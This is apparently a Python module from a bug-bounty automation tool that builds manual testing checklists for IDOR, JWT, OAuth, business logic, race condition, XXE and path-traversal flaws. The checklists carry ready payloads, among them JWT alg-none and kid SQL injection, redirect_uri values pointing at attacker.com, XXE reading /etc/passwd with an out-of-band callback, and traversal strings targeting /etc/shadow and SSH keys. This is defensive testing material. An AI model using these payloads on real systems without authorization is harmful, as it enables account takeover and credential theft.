"""
TaskQueue — generates human-readable step-by-step testing checklists.
Triggered by keywords found in discovered endpoints and scan findings.
"""

import json

from core.auth_manager import list_session_names
from db.findings import FindingsDB
from modules.scanner.idor_check import extract_id_candidates

TASK_TRIGGERS = {
    "idor":           ["user_id", "order_id", "account", "profile", "object", "record", "id="],
    "jwt_bypass":     ["jwt", "token", "bearer", "authorization", "auth"],
    "oauth_flaws":    ["oauth", "redirect_uri", "code=", "authorize", "sso", "callback"],
    "business_logic": ["payment", "coupon", "discount", "price", "cart", "checkout", "redeem"],
    "race_condition": ["vote", "transfer", "redeem", "limit", "quota"],
    "xxe":            ["xml", "soap", "wsdl", "rss", "atom", "feed"],
    "path_traversal": ["file=", "path=", "dir=", "load=", "include=", "template="],
}


class TaskQueue:
    def __init__(self, config_path: str = "config.yaml"):
        self.db = FindingsDB()
        self.config_path = config_path

    def generate(self, findings: list, assets: dict, run_id: int) -> list:
        tasks = []
        endpoints = assets.get("js_endpoints", [])
        endpoints += [f.get("endpoint", "") for f in findings if f.get("endpoint")]
        live_hosts = assets.get("live_hosts", [])
        base_url = live_hosts[0] if live_hosts else "https://target.com"
        self._session_names = list_session_names(self.config_path)
        self._id_candidate_urls = [c[0] for c in extract_id_candidates(endpoints)][:5]

        triggered: set = set()

        for endpoint in endpoints:
            endpoint_lower = endpoint.lower()
            for category, keywords in TASK_TRIGGERS.items():
                if category in triggered:
                    continue
                if any(kw in endpoint_lower for kw in keywords):
                    triggered.add(category)

        # Always include IDOR and business logic
        triggered.update(["idor", "business_logic"])

        builders = {
            "idor":           self._idor_task,
            "jwt_bypass":     self._jwt_task,
            "oauth_flaws":    self._oauth_task,
            "business_logic": self._logic_task,
            "race_condition": self._race_task,
            "xxe":            self._xxe_task,
            "path_traversal": self._traversal_task,
        }

        for category in triggered:
            builder = builders.get(category)
            if builder:
                task = builder(base_url, assets, findings)
                if task:
                    tasks.append(task)
                    self.db.save_human_task(
                        run_id=run_id,
                        title=task["title"],
                        steps=task["steps"],
                        category=category,
                        severity=task["severity"],
                        target_url=base_url,
                    )
        return tasks

    def _idor_task(self, base_url: str, assets: dict, findings: list) -> dict:
        session_names = getattr(self, "_session_names", [])
        candidate_urls = getattr(self, "_id_candidate_urls", [])

        if len(session_names) >= 2:
            # Real accounts are configured — modules/scanner/idor_check.py
            # already ran automated cross-session checks on every
            # ID-bearing endpoint found during recon (read-only, GET
            # only). This manual task covers exactly what that can't
            # safely automate: state-changing requests.
            intro = [
                f"Automated cross-account IDOR checks already ran using configured sessions "
                f"{', '.join(repr(n) for n in session_names)} — see findings tagged 'idor_check' "
                f"and run `autohunt triage` to review them before assuming they're confirmed.",
                "Automated checks are GET-only by design (no tool should mutate real data on a "
                "live target unsupervised) — everything below needs a human:",
            ]
            if candidate_urls:
                intro.append(
                    "ID-bearing endpoints already identified for manual follow-up: "
                    + "; ".join(candidate_urls)
                )
            a, b = session_names[0], session_names[1]
            steps = intro + [
                f"As '{a}': perform an action creating a resource (order, message, profile update) — "
                f"note the ID in the URL/response",
                f"Using the '{b}' session, repeat the SAME requests above with POST/PUT/DELETE/PATCH "
                f"against '{a}''s object ID — the automated check never tries these, only GET",
                f"Test mass assignment as '{b}': add extra fields to a request body on your own object "
                f"(e.g. {{'role': 'admin', 'user_id': '<{a}'s id>'}}) and see if the server honors them",
                "Test parameter pollution: ?user_id=<their_id>&user_id=<your_id>",
                "Document full request/response pairs for anything that crosses the account boundary",
            ]
        else:
            steps = [
                f"Create two test accounts (User A and User B) at {base_url}/register",
                "As User A: perform an action creating a resource (order, message, profile update) — note the ID in URL/response",
                "Open an incognito window and log in as User B",
                f"Navigate to: {base_url}/api/[resource]/[ID_from_User_A]",
                "If User B can see User A's data → Critical IDOR confirmed. Document the request/response pair.",
                "Test sequential IDs: original ID ±1, ±2, ±100",
                "Test UUID prediction: check if UUIDs are sequential or time-based (use uuid-to-timestamp tools)",
                "Test HTTP method switching: GET vs POST vs PUT vs DELETE with User B's token on User A's object",
                "Test parameter pollution: ?user_id=victim_id&user_id=attacker_id",
                "Test mass assignment: send extra fields in JSON body (e.g. { 'role': 'admin', 'user_id': victim_id })",
                "Screenshot all confirmed accesses with full Burp request/response for report",
                "Tip: configure auth.sessions in config.yaml with two real test accounts to get "
                "automated cross-account GET-based IDOR checks on every run — this checklist stays "
                "the fallback for anything only a human can safely try.",
            ]

        return {
            "title": "IDOR — Access another user's data via object reference manipulation",
            "severity": "critical",
            "steps": steps,
        }

    def _jwt_task(self, base_url: str, assets: dict, findings: list) -> dict:
        return {
            "title": "JWT Manipulation — Algorithm confusion, none-attack, key injection",
            "severity": "high",
            "steps": [
                f"Log in at {base_url} and capture the JWT from Authorization header or cookie in Burp Suite",
                "Decode at https://jwt.io — inspect the header 'alg' field and all claims",
                "=== Algorithm Confusion (RS256 → HS256) ===",
                f"  Fetch the public key: GET {base_url}/.well-known/jwks.json or /jwks",
                "  Change header 'alg' from RS256 to HS256",
                "  Sign the modified token using the public key as the HMAC secret",
                "  Send to a privileged endpoint: GET /api/admin/users",
                "=== None Algorithm Attack ===",
                "  Change header 'alg' to 'none' (also try 'None', 'NONE', 'nOnE')",
                "  Remove the signature entirely, keep trailing dot: eyJ...header.eyJ...payload.",
                "  Test against all authenticated endpoints",
                "=== 'kid' Header SQL Injection ===",
                "  If 'kid' field exists, inject: kid: ' UNION SELECT 'mysecret'-- -",
                "  Sign token with HMAC using 'mysecret' as secret",
                "=== Expiry Bypass ===",
                "  Modify 'exp' claim to year 2099 Unix timestamp",
                "  Modify 'nbf' and 'iat' to match",
                "  Re-sign with known key and test",
                "Document any endpoint that accepts a manipulated token",
            ],
        }

    def _oauth_task(self, base_url: str, assets: dict, findings: list) -> dict:
        return {
            "title": "OAuth 2.0 — redirect_uri bypass and account takeover chain",
            "severity": "high",
            "steps": [
                f"Start the OAuth login flow at {base_url}, intercept in Burp Suite",
                "Locate the authorization request: GET /oauth/authorize?...&redirect_uri=...&state=...",
                "=== redirect_uri Bypass ===",
                "  Try: redirect_uri=https://legitimate.com.attacker.com",
                "  Try path append: redirect_uri=https://legit.com/callback/../../../attacker",
                "  Try subdomain: redirect_uri=https://attacker.legit.com",
                "  Try open redirect chain: redirect_uri=https://legit.com/redir?url=https://attacker.com",
                "  Try regex bypass: redirect_uri=https://legit.com%20https://attacker.com",
                "=== State Parameter (CSRF) ===",
                "  Remove 'state' parameter entirely — if login succeeds, CSRF on OAuth is possible",
                "  Try reusing an old state value",
                "=== Authorization Code Theft ===",
                "  If redirect_uri is accepted, capture the 'code' parameter from the redirect",
                "  POST to token endpoint: code=[stolen_code]&redirect_uri=attacker.com",
                "  Use the access token to call /api/me — confirm victim account access",
                "=== PKCE Downgrade ===",
                "  Try removing code_challenge and code_challenge_method parameters",
                "  Try code_challenge_method=plain with a predictable verifier",
            ],
        }

    def _logic_task(self, base_url: str, assets: dict, findings: list) -> dict:
        session_names = getattr(self, "_session_names", [])
        intro = [f"Navigate to checkout/payment flow at {base_url}"]
        if session_names:
            intro = [
                f"Use the configured session(s) ({', '.join(repr(n) for n in session_names)}) "
                f"to log in — business logic flaws are inherently about what an authenticated "
                f"account can be tricked into doing, so an authenticated session is a prerequisite "
                f"here, not optional. AutoHunt doesn't automate this category at all (business "
                f"logic has no generic signature a scanner can recognize) — it's entirely manual.",
                f"Navigate to checkout/payment flow at {base_url}",
            ]
        return {
            "title": "Business Logic — Payment manipulation, workflow bypass, privilege escalation",
            "severity": "high",
            "steps": intro + [
                "=== Negative Quantity ===",
                "  Add item to cart, intercept cart update in Burp",
                "  Change quantity: 1 → -1. Does the total become negative (store owes you)?",
                "=== Price Manipulation ===",
                "  Intercept checkout POST request",
                "  Find 'price', 'amount', or 'total' parameter",
                "  Change value to 0 or 0.01 — does server trust client-supplied price?",
                "=== Coupon Stacking ===",
                "  Apply a valid discount code, then re-send the apply-coupon request 5 more times",
                "  Or apply two different coupons simultaneously",
                "=== Workflow Skip ===",
                "  Complete step 1 of checkout, then directly POST to the step 3 endpoint",
                "  Try accessing /checkout/confirmation without a valid payment_id",
                "=== Account Tier Bypass ===",
                "  If premium features exist, change 'plan', 'tier', 'account_type' in API requests",
                "  Try accessing /api/premium/* endpoints with a free account token",
                "=== Referral Abuse ===",
                "  If referral system exists, refer yourself using alternate email",
                "  Check if you can refer in a loop (A refers B, B refers A)",
            ],
        }

    def _race_task(self, base_url: str, assets: dict, findings: list) -> dict:
        return {
            "title": "Race Condition — Single-use token bypass, concurrent limit exploitation",
            "severity": "high",
            "steps": [
                "Identify a single-use action: redeem gift card, vote, transfer funds, use invite link",
                "=== Burp Suite Turbo Intruder ===",
                "  Send the target request to Turbo Intruder (right-click → Extensions → Turbo Intruder)",
                "  Use the race template script",
                "  Set 20 concurrent workers, single-packet attack if HTTP/2 is supported",
                "  Fire all requests simultaneously and observe if the action executes > 1 time",
                "=== curl Parallel Test ===",
                "  for i in $(seq 1 20); do curl -s -X POST [endpoint] -H 'Cookie: [session]' -d '[data]' & done; wait",
                "  Check account balance/credit/vote count — did it change by >1?",
                "=== Password Reset Race ===",
                "  Request two password reset tokens simultaneously for the same account",
                "  Attempt to use both tokens — if both work, race condition exists",
                "=== Limit Bypass ===",
                "  Find an endpoint with rate limiting (429 after N attempts)",
                "  Send N+1 requests simultaneously in a single burst",
                "  Did any succeed past the limit?",
                "Document timing, number of executions, and all server responses",
            ],
        }

    def _xxe_task(self, base_url: str, assets: dict, findings: list) -> dict:
        return {
            "title": "XXE — XML External Entity injection in XML-accepting endpoints",
            "severity": "high",
            "steps": [
                "Find an endpoint that accepts XML input (Content-Type: application/xml or text/xml)",
                "=== Basic XXE (file read) ===",
                "  Send: <?xml version='1.0'?><!DOCTYPE foo [<!ENTITY xxe SYSTEM 'file:///etc/passwd'>]><root>&xxe;</root>",
                "  If /etc/passwd contents appear in response → XXE confirmed",
                "=== Blind XXE via OOB ===",
                "  Send: <!DOCTYPE foo [<!ENTITY xxe SYSTEM 'http://your-interactsh-server.oast.pro/xxe'>]><root>&xxe;</root>",
                "  Check interactsh for incoming HTTP/DNS request",
                "=== XXE via SVG upload ===",
                "  If image upload exists, upload an SVG containing XXE payload",
                "  SVG: <svg xmlns='http://www.w3.org/2000/svg'><image href='file:///etc/passwd'/></svg>",
                "=== XXE via XLSX/DOCX ===",
                "  If file import exists, craft a malicious .xlsx with XXE in the xl/workbook.xml",
                "Document full request/response for each confirmed vector",
            ],
        }

    def _traversal_task(self, base_url: str, assets: dict, findings: list) -> dict:
        return {
            "title": "Path Traversal — Read arbitrary files via directory traversal",
            "severity": "high",
            "steps": [
                "Find endpoints with file/path parameters: ?file=, ?path=, ?template=, ?include=",
                "=== Basic Traversal ===",
                "  Try: ?file=../../../etc/passwd",
                "  Try: ?file=....//....//....//etc/passwd",
                "  Try URL-encoded: ?file=%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
                "  Try double-encoded: ?file=%252e%252e%252f",
                "=== Windows targets ===",
                "  Try: ?file=..\\..\\..\\windows\\win.ini",
                "  Try: ?file=....\\\\....\\\\....\\\\windows\\\\win.ini",
                "=== Null byte bypass ===",
                "  Try: ?file=../../../etc/passwd%00.jpg",
                "=== High-value target files ===",
                "  Linux: /etc/passwd, /etc/shadow, /proc/self/environ, /app/.env, ~/.ssh/id_rsa",
                "  Web: ../../../var/www/html/config.php, ../config/database.yml",
                "  App: /proc/self/cmdline, /app/config.json",
                "Screenshot the full response for any successful file read",
            ],
        }
